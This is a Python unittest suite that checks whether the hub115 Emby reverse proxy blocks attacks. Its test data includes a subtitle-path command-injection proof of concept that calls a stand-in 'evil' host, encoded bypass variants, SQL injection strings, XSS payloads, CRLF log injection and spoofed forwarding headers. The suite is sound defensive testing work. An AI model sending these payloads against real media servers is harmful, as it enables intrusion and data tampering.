# -*- coding: utf-8 -*-
"""End-to-end security tests for hub115 Emby reverse proxy."""

from __future__ import annotations

import http.client
import http.server
import json
import logging
import socket
import tempfile
import threading
import unittest
import urllib.parse
from pathlib import Path
from typing import Any

from hub115.core.config import (
    DEFAULT_VIDEO_EXTS,
    AccountCfg,
    EmbyCfg,
    FilterCfg,
    HubConfig,
    ProxyCfg,
    SafetyCfg,
    SubtitleCfg,
)
from hub115.proxy.server import ProxyRuntime, _ProxyServer, _make_handler


class _ListLogHandler(logging.Handler):
    def __init__(self) -> None:
        super().__init__()
        self.records: list[str] = []

    def emit(self, record: logging.LogRecord) -> None:
        self.records.append(self.format(record))


def _make_cfg(tmp: Path, emby_url: str) -> HubConfig:
    return HubConfig(
        config_path=tmp / "config.json",
        base_url="http://127.0.0.1:8098",
        db_path=tmp / "hub115.db",
        log_dir=tmp / "logs",
        account=AccountCfg(),
        filters=FilterCfg(video_exts=frozenset(DEFAULT_VIDEO_EXTS)),
        subtitles=SubtitleCfg(),
        safety=SafetyCfg(),
        mappings=(),
        emby=EmbyCfg(url=emby_url, api_key="test-emby-key"),
        proxy=ProxyCfg(
            emby_url=emby_url,
            emby_api_key="test-emby-key",
            vault_key_path=tmp / "vault.key",
        ),
    )


class _MockEmbyServer:
    """Real local HTTP server recording all requests forwarded by Hub115ProxyHandler."""

    def __init__(self) -> None:
        self.lock = threading.Lock()
        self.requests: list[dict[str, Any]] = []
        outer = self

        class MockEmbyHandler(http.server.BaseHTTPRequestHandler):
            protocol_version = "HTTP/1.1"

            def log_message(self, format: str, *args: Any) -> None:  # noqa: A002
                return

            def _handle_any(self) -> None:
                # WebSocket handshake echo for WS passthrough verification
                if (self.headers.get("Upgrade") or "").lower() == "websocket":
                    with outer.lock:
                        outer.requests.append(
                            {
                                "method": self.command,
                                "path": self.path,
                                "headers": list(self.headers.items()),
                                "body": b"",
                            }
                        )
                    resp = (
                        b"HTTP/1.1 101 Switching Protocols\r\n"
                        b"Upgrade: websocket\r\n"
                        b"Connection: Upgrade\r\n"
                        b"\r\n"
                    )
                    self.connection.sendall(resp)
                    data = self.connection.recv(1024)
                    if data:
                        self.connection.sendall(b"echo:" + data)
                    self.close_connection = True
                    return

                cl = int(self.headers.get("Content-Length") or 0)
                body = self.rfile.read(cl) if cl > 0 else b""
                with outer.lock:
                    outer.requests.append(
                        {
                            "method": self.command,
                            "path": self.path,
                            "headers": list(self.headers.items()),
                            "body": body,
                        }
                    )

                if "authenticatebyname" in self.path.lower():
                    payload = json.dumps(
                        {"User": {"Id": "u1", "Name": "alice"}, "AccessToken": "tok-abc"}
                    ).encode("utf-8")
                    ctype = "application/json; charset=utf-8"
                elif "/subtitles/" in self.path.lower():
                    payload = b"1\n00:00:00,000 --> 00:00:01,000\nhello\n"
                    ctype = "text/plain; charset=utf-8"
                else:
                    payload = json.dumps({"ok": True, "path": self.path}).encode("utf-8")
                    ctype = "application/json; charset=utf-8"

                self.send_response(200)
                self.send_header("Content-Type", ctype)
                self.send_header("Content-Length", str(len(payload)))
                self.end_headers()
                if self.command != "HEAD":
                    self.wfile.write(payload)

            do_GET = _handle_any
            do_HEAD = _handle_any
            do_POST = _handle_any
            do_PUT = _handle_any
            do_DELETE = _handle_any
            do_OPTIONS = _handle_any
            do_PATCH = _handle_any

        self.httpd = http.server.ThreadingHTTPServer(("127.0.0.1", 0), MockEmbyHandler)
        self.httpd.daemon_threads = True
        self.port = self.httpd.server_address[1]
        self.url = f"http://127.0.0.1:{self.port}"
        self._thread = threading.Thread(target=self.httpd.serve_forever, kwargs={"poll_interval": 0.05}, daemon=True)
        self._thread.start()

    def clear(self) -> None:
        with self.lock:
            self.requests.clear()

    def snapshot(self) -> list[dict[str, Any]]:
        with self.lock:
            return list(self.requests)

    def close(self) -> None:
        self.httpd.shutdown()
        self.httpd.server_close()


class _ProxyHarness:
    """Starts real _ProxyServer + Hub115ProxyHandler, optionally simulating an untrusted peer IP."""

    def __init__(self, rt: ProxyRuntime, *, override_peer_ip: str | None = None) -> None:
        base_cls = _make_handler(rt)
        if override_peer_ip is not None:
            peer_ip = override_peer_ip

            class PeerOverrideHandler(base_cls):  # type: ignore[misc,valid-type]
                def handle(self) -> None:
                    self.client_address = (peer_ip, self.client_address[1])
                    super().handle()

            handler_cls = PeerOverrideHandler
        else:
            handler_cls = base_cls

        self.httpd = _ProxyServer(("127.0.0.1", 0), handler_cls)
        self.port = self.httpd.server_address[1]
        self._thread = threading.Thread(target=self.httpd.serve_forever, kwargs={"poll_interval": 0.05}, daemon=True)
        self._thread.start()

    def request(
        self,
        method: str,
        path: str,
        *,
        headers: dict[str, str] | list[tuple[str, str]] | None = None,
        body: bytes | None = None,
    ) -> tuple[int, dict[str, str], bytes]:
        conn = http.client.HTTPConnection("127.0.0.1", self.port, timeout=10.0)
        try:
            conn.putrequest(method, path, skip_host=False, skip_accept_encoding=True)
            hdr_items: list[tuple[str, str]]
            if headers is None:
                hdr_items = []
            elif isinstance(headers, dict):
                hdr_items = list(headers.items())
            else:
                hdr_items = list(headers)
            has_cl = any(k.lower() == "content-length" for k, _ in hdr_items)
            for k, v in hdr_items:
                conn.putheader(k, v)
            if body is not None and not has_cl:
                conn.putheader("Content-Length", str(len(body)))
            conn.endheaders(body)
            resp = conn.getresponse()
            data = resp.read()
            resp_hdrs = {k.lower(): v for k, v in resp.getheaders()}
            return resp.status, resp_hdrs, data
        finally:
            conn.close()

    def close(self) -> None:
        self.httpd.shutdown()
        self.httpd.server_close()


class TestEmbyProxySecurity(unittest.TestCase):
    def setUp(self) -> None:
        self._td = tempfile.TemporaryDirectory()
        self.upstream = _MockEmbyServer()
        self.cfg = _make_cfg(Path(self._td.name), self.upstream.url)
        self.logger = logging.getLogger(f"test-emby-sec-{id(self)}")
        self.logger.setLevel(logging.DEBUG)
        self.logger.propagate = False
        self.log_handler = _ListLogHandler()
        self.logger.addHandler(self.log_handler)
        self.rt = ProxyRuntime(self.cfg, self.logger)
        self.trusted_proxy = _ProxyHarness(self.rt)
        self.untrusted_proxy = _ProxyHarness(self.rt, override_peer_ip="203.0.113.50")

    def tearDown(self) -> None:
        self.untrusted_proxy.close()
        self.trusted_proxy.close()
        self.rt.close()
        self.upstream.close()
        self.logger.removeHandler(self.log_handler)
        self._td.cleanup()

    # ------------------------------------------------------------ 1. Subtitle Stream.{Format} RCE
    def test_subtitle_legitimate_passthrough(self) -> None:
        valid_cases = [
            ("GET", "/Videos/12345/ms_abc123/Subtitles/2/Stream.srt"),
            ("HEAD", "/Videos/12345/ms_abc123/Subtitles/2/Stream.srt"),
            ("GET", "/emby/Items/12345/ms_abc123/Subtitles/2/0/Stream.vtt?StartPositionTicks=0"),
            ("HEAD", "/emby/Items/12345/ms_abc123/Subtitles/2/10000000/Stream.ass"),
            ("GET", "/emby/emby//Videos/12345/ms_abc123/Subtitles/0/Stream.webvtt"),
            ("GET", "/Videos/12345/subtitles/Subtitles/2/Stream.srt"),
            ("GET", "/emby/Items/12345/Subtitles/Subtitles/2/10000000/Stream.vtt"),
        ]
        for method, path in valid_cases:
            with self.subTest(method=method, path=path):
                self.upstream.clear()
                code, _, _ = self.trusted_proxy.request(method, path)
                self.assertEqual(code, 200)
                reqs = self.upstream.snapshot()
                self.assertEqual(len(reqs), 1)
                self.assertEqual(reqs[0]["method"], method)
                self.assertEqual(reqs[0]["path"], path)

    def test_subtitle_rce_attacks_blocked_never_reach_upstream(self) -> None:
        attack_cases = [
            # Original GHSA-vfxf-qh5w-fjfw PoC
            ("GET", '/Videos/123/ms1/Subtitles/2/Stream.srt%5c%22%20-f%20ac4%20-i%20http://evil/x'),
            ("GET", '/Videos/123/ms1/Subtitles/2/Stream.srt\\"%20-f%20ac4'),
            # Double encoding
            ("GET", "/Videos/123/ms1/Subtitles/2/Stream.srt%255c%2522"),
            # Encoded route + encoded dot/format
            ("GET", "/Videos/123/ms1/%53ubtitles/2/Stream%2esrt%5c%22"),
            # /Items variant and StartPositionTicks variant
            ("GET", "/emby/Items/123/ms1/Subtitles/2/0/Stream.srt%20-f%20lavfi"),
            ("HEAD", "/Items/123/ms1/Subtitles/2/Stream.srt%5c%22"),
            ("POST", "/emby/Videos/123/ms1/Subtitles/2/0/Stream.srt-bad"),
            # Multi-slash / double leading slash bypass attempt
            ("GET", "//Videos/123/ms1/Subtitles/2/Stream.srt%5c%22"),
            ("GET", "/emby//Items/123/ms1//Subtitles/2/Stream.srt:bad"),
            # Encoded slash inside Format or between segments
            ("GET", "/Videos/123/ms1/Subtitles/2/Stream.srt%22%20%2Ftmp%2Fpwn"),
            ("GET", "/Videos/123/ms1/Subtitles%2f2%2fStream.srt%22"),
            # Invalid Index / StartPositionTicks
            ("GET", "/Videos/123/ms1/Subtitles/abc/Stream.srt"),
            ("GET", "/Videos/123/ms1/Subtitles/2/not_digits/Stream.srt"),
            # Invalid Format (empty, dot, >16 chars)
            ("GET", "/Videos/123/ms1/Subtitles/2/Stream."),
            ("GET", "/Videos/123/ms1/Subtitles/2/Stream.srt.extra"),
            ("GET", "/Videos/123/ms1/Subtitles/2/Stream.a1234567890123456"),
            # Malicious Id / MediaSourceId
            ("GET", "/Videos/123%22bad/ms1/Subtitles/2/Stream.srt"),
            ("GET", "/Videos/123/ms1%5cbad/Subtitles/2/Stream.srt"),
            # Fallback: subtitles + stream.*
            ("GET", "/Custom/123/Subtitles/2/Stream.srt%5c%22"),
        ]
        for method, path in attack_cases:
            with self.subTest(method=method, path=path):
                self.upstream.clear()
                code, _, _ = self.trusted_proxy.request(method, path)
                self.assertEqual(code, 400, f"Expected 400 for {method} {path}, got {code}")
                self.assertEqual(self.upstream.snapshot(), [], f"Attack reached upstream: {method} {path}")

    def test_subtitle_blocked_log_is_sanitized_and_bounded(self) -> None:
        self.log_handler.records.clear()
        evil_path = "/Videos/123/ms1/Subtitles/2/Stream.srt%0d%0aFAKE_LOG_LINE?api_key=SECRET123&x=" + ("A" * 500)
        code, _, _ = self.trusted_proxy.request("GET", evil_path)
        self.assertEqual(code, 400)
        self.assertTrue(self.log_handler.records, "Expected a warning log entry")
        joined = "\n".join(self.log_handler.records)
        self.assertNotIn("SECRET123", joined)
        self.assertNotIn("\r", joined)
        self.assertEqual(len(self.log_handler.records), 1)
        self.assertNotIn("\n", self.log_handler.records[0])
        self.assertLess(len(self.log_handler.records[0]), 400)

    # ------------------------------------------------------------ 2. Reverse proxy header sanitization
    def test_untrusted_peer_spoofed_proxy_headers_stripped_and_rewritten(self) -> None:
        self.upstream.clear()
        code, _, _ = self.untrusted_proxy.request(
            "GET",
            "/System/Info/Public",
            headers=[
                ("x-real-ip", "127.0.0.1"),
                ("X-Forwarded-For", "127.0.0.1, 10.0.0.1"),
                ("X-Forwarded-Proto", "https"),
                ("X-Forwarded-Host", "spoofed.local"),
                ("Forwarded", "for=127.0.0.1;proto=https"),
                ("CF-Connecting-IP", "127.0.0.1"),
                ("Host", "emby.example.com"),
            ],
        )
        self.assertEqual(code, 200)
        reqs = self.upstream.snapshot()
        self.assertEqual(len(reqs), 1)
        hdrs = reqs[0]["headers"]
        lower_map: dict[str, list[str]] = {}
        for k, v in hdrs:
            lower_map.setdefault(k.lower(), []).append(v)

        self.assertEqual(lower_map.get("x-real-ip"), ["203.0.113.50"])
        self.assertEqual(lower_map.get("x-forwarded-for"), ["203.0.113.50"])
        self.assertNotIn("x-forwarded-proto", lower_map)
        self.assertNotIn("x-forwarded-host", lower_map)
        self.assertNotIn("forwarded", lower_map)
        self.assertNotIn("cf-connecting-ip", lower_map)
        self.assertEqual(lower_map.get("host"), ["emby.example.com"])

    def test_trusted_peer_forwards_client_ip_without_duplicate_case_headers(self) -> None:
        self.upstream.clear()
        code, _, _ = self.trusted_proxy.request(
            "GET",
            "/System/Info/Public",
            headers=[
                ("x-real-ip", "127.0.0.99"),
                ("x-forwarded-for", "198.51.100.42, 10.0.0.2"),
                ("X-Forwarded-Proto", "https"),
                ("Forwarded", "for=198.51.100.42"),
            ],
        )
        self.assertEqual(code, 200)
        reqs = self.upstream.snapshot()
        self.assertEqual(len(reqs), 1)
        hdrs = reqs[0]["headers"]
        real_ip_entries = [(k, v) for k, v in hdrs if k.lower() == "x-real-ip"]
        xff_entries = [(k, v) for k, v in hdrs if k.lower() == "x-forwarded-for"]
        self.assertEqual(real_ip_entries, [("X-Real-IP", "198.51.100.42")])
        self.assertEqual(xff_entries, [("X-Forwarded-For", "198.51.100.42")])
        self.assertFalse(any(k.lower() in ("x-forwarded-proto", "x-forwarded-host", "forwarded", "cf-connecting-ip") for k, _ in hdrs))

    def test_websocket_passthrough_preserved_and_headers_sanitized(self) -> None:
        self.upstream.clear()
        sock = socket.create_connection(("127.0.0.1", self.untrusted_proxy.port), timeout=5.0)
        try:
            req = (
                b"GET /embywebsocket?api_key=abc&deviceId=dev1 HTTP/1.1\r\n"
                b"Host: emby.example.com\r\n"
                b"Upgrade: websocket\r\n"
                b"Connection: Upgrade\r\n"
                b"Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\n"
                b"Sec-WebSocket-Version: 13\r\n"
                b"x-real-ip: 127.0.0.1\r\n"
                b"X-Forwarded-For: 127.0.0.1\r\n"
                b"\r\n"
            )
            sock.sendall(req)
            resp = sock.recv(4096)
            self.assertIn(b"101 Switching Protocols", resp)
            sock.sendall(b"ping")
            echoed = sock.recv(4096)
            self.assertEqual(echoed, b"echo:ping")
        finally:
            sock.close()
        reqs = self.upstream.snapshot()
        self.assertEqual(len(reqs), 1)
        hdr_map = {k.lower(): v for k, v in reqs[0]["headers"]}
        self.assertEqual(hdr_map.get("x-real-ip"), "203.0.113.50")
        self.assertEqual(hdr_map.get("x-forwarded-for"), "203.0.113.50")

    # ------------------------------------------------------------ 3. Login Username & Header Stored XSS
    def test_login_username_xss_blocked_and_password_never_logged(self) -> None:
        cases = [
            ("/Users/AuthenticateByName", "application/json", json.dumps({"Username": "<xss>", "Pw": "SuperSecretPw99"}).encode("utf-8")),
            ("/emby/Users/AuthenticateByName", "application/json", json.dumps({"Username": "<style>body{}</style>", "Pw": "SuperSecretPw99"}).encode("utf-8")),
            ("/%55sers/AuthenticateByName", "application/json", json.dumps({"Username": "a<b", "Pw": "SuperSecretPw99"}).encode("utf-8")),
            ("//Users/AuthenticateByName", "application/x-www-form-urlencoded", b"Username=alice%3Cimg%3E&Pw=SuperSecretPw99"),
            ("/Users/AuthenticateByName", "application/json", json.dumps({"Username": "bad\x00user", "Pw": "SuperSecretPw99"}).encode("utf-8")),
            ("/foo/../Users/AuthenticateByName", "application/json", b'\xef\xbb\xbf{"Username":"<svg>","Pw":"SuperSecretPw99"}'),
        ]
        for path, ctype, body in cases:
            with self.subTest(path=path, ctype=ctype):
                self.upstream.clear()
                self.log_handler.records.clear()
                code, _, _ = self.trusted_proxy.request(
                    "POST",
                    path,
                    headers={"Content-Type": ctype},
                    body=body,
                )
                self.assertEqual(code, 400)
                self.assertEqual(self.upstream.snapshot(), [])
                joined_logs = "\n".join(self.log_handler.records)
                self.assertNotIn("SuperSecretPw99", joined_logs)

    def test_login_normal_request_passthrough_with_intact_body(self) -> None:
        self.upstream.clear()
        payload = json.dumps({"Username": "alice@example.com", "Pw": "CorrectHorse1!"}).encode("utf-8")
        code, _, data = self.trusted_proxy.request(
            "POST",
            "/emby/Users/AuthenticateByName",
            headers={"Content-Type": "application/json"},
            body=payload,
        )
        self.assertEqual(code, 200)
        self.assertEqual(json.loads(data.decode("utf-8"))["AccessToken"], "tok-abc")
        reqs = self.upstream.snapshot()
        self.assertEqual(len(reqs), 1)
        self.assertEqual(reqs[0]["body"], payload)

    def test_emby_headers_xss_blocked_across_methods(self) -> None:
        bad_headers = [
            ("GET", {"X-Emby-Client": "<script>alert(1)</script>"}),
            ("HEAD", {"x-emby-device": "Chrome<svg/onload=1>"}),
            ("POST", {"X-Emby-Authorization": 'MediaBrowser Client="Emby", Device="<b>x</b>"'}),
            ("GET", {"Authorization": 'MediaBrowser Client="<img src=x>"'}),
        ]
        for method, hdrs in bad_headers:
            with self.subTest(method=method, hdrs=hdrs):
                self.upstream.clear()
                code, _, _ = self.trusted_proxy.request(method, "/System/Info/Public", headers=hdrs)
                self.assertEqual(code, 400)
                self.assertEqual(self.upstream.snapshot(), [])

    # ------------------------------------------------------------ 4. /Users/Public missing/empty DeviceId
    def test_users_public_missing_or_empty_device_id_injected(self) -> None:
        cases = [
            ("GET", "/Users/Public", {}),
            ("HEAD", "/emby/Users/Public", {}),
            ("GET", "/%55sers/Public/", {"X-Emby-Authorization": 'MediaBrowser Client="Emby", Device="Web", DeviceId=""'}),
            ("GET", "/Users/Public?X-Emby-Device-Id=", {}),
            ("GET", "//Users/Public?foo=bar", {"X-Emby-Device-Id": "   "}),
            ("GET", "/foo/../Users/Public", {}),
        ]
        for method, path, hdrs in cases:
            with self.subTest(method=method, path=path, hdrs=hdrs):
                self.upstream.clear()
                code, _, _ = self.trusted_proxy.request(method, path, headers=hdrs)
                self.assertEqual(code, 200)
                reqs = self.upstream.snapshot()
                self.assertEqual(len(reqs), 1)
                qs = urllib.parse.parse_qs(urllib.parse.urlsplit(reqs[0]["path"]).query, keep_blank_values=True)
                dev_vals = [v for k, vs in qs.items() if k.lower() == "x-emby-device-id" for v in vs]
                self.assertEqual(len(dev_vals), 1, f"Expected single injected X-Emby-Device-Id in {reqs[0]['path']}")
                self.assertTrue(dev_vals[0].strip(), "Injected X-Emby-Device-Id must be non-empty")

    def test_users_public_existing_device_id_preserved(self) -> None:
        cases = [
            ("/Users/Public?X-Emby-Device-Id=dev-query-1", {}),
            ("/emby/Users/Public", {"X-Emby-Device-Id": "dev-hdr-2"}),
            ("/Users/Public", {"X-Emby-Authorization": 'MediaBrowser Client="Emby", Device="Web", DeviceId="dev-auth-3"'}),
            ("/Users/Public", {"Authorization": 'MediaBrowser Client="Emby", DeviceId="dev-auth-4"'}),
        ]
        for path, hdrs in cases:
            with self.subTest(path=path, hdrs=hdrs):
                self.upstream.clear()
                code, _, _ = self.trusted_proxy.request("GET", path, headers=hdrs)
                self.assertEqual(code, 200)
                reqs = self.upstream.snapshot()
                self.assertEqual(len(reqs), 1)
                self.assertEqual(reqs[0]["path"], path)

    # ------------------------------------------------------------ 5. /Connect/Exchange empty ConnectUserId
    def test_connect_exchange_missing_or_invalid_user_id_blocked(self) -> None:
        bad_cases = [
            ("GET", "/Connect/Exchange"),
            ("GET", "/emby/Connect/Exchange?ConnectUserId="),
            ("POST", "/Connect/Exchange?connectuserid=%20%20"),
            ("HEAD", "/%43onnect/Exchange"),
            ("GET", "//Connect/Exchange?ConnectUserId=bad/id"),
            ("GET", "/Connect/Exchange?ConnectUserId=abc_123&connectuserid="),
            ("GET", "/Connect/Exchange?ConnectUserId=" + ("a" * 129)),
            ("GET", "/foo/../Connect/Exchange"),
        ]
        for method, path in bad_cases:
            with self.subTest(method=method, path=path):
                self.upstream.clear()
                code, _, _ = self.trusted_proxy.request(method, path)
                self.assertEqual(code, 400)
                self.assertEqual(self.upstream.snapshot(), [])

    def test_connect_exchange_valid_user_id_allowed(self) -> None:
        for method, path in (
            ("GET", "/Connect/Exchange?ConnectUserId=abc_123"),
            ("POST", "/emby/Connect/Exchange?connectuserid=User-01_xyz"),
        ):
            with self.subTest(method=method, path=path):
                self.upstream.clear()
                code, _, _ = self.trusted_proxy.request(method, path)
                self.assertEqual(code, 200)
                self.assertEqual(len(self.upstream.snapshot()), 1)

    # ------------------------------------------------------------ 6. SortBy SQLi
    def test_sortby_valid_allowed_and_sqli_blocked(self) -> None:
        for path in (
            "/Items?SortBy=SortName,ProductionYear",
            "/emby/Users/u1/Items?sortby=DateCreated,%20SortName",
            "/Items?SortBy=SortName%2C%C2%A0ProductionYear",
            "/Items?SortBy=",
        ):
            with self.subTest(valid_path=path):
                self.upstream.clear()
                code, _, _ = self.trusted_proxy.request("GET", path)
                self.assertEqual(code, 200)
                self.assertEqual(len(self.upstream.snapshot()), 1)

        bad_paths = [
            "/Items?SortBy=CASE%20WHEN%20(1=1)%20THEN%20SortName%20END",
            "/emby/Items?sortby=SortName;DROP%20TABLE%20MediaItems--",
            "/Items?SortBy=SortName'OR'1'='1",
            "/Items?SortBy=SortName/*comment*/",
            "/Items?SortBy=SortName&sortby=(SELECT%201)",
            "/Items?SortBy=" + ("A" * 257),
        ]
        for path in bad_paths:
            with self.subTest(bad_path=path):
                self.upstream.clear()
                code, _, _ = self.trusted_proxy.request("GET", path)
                self.assertEqual(code, 400)
                self.assertEqual(self.upstream.snapshot(), [])


if __name__ == "__main__":
    unittest.main()
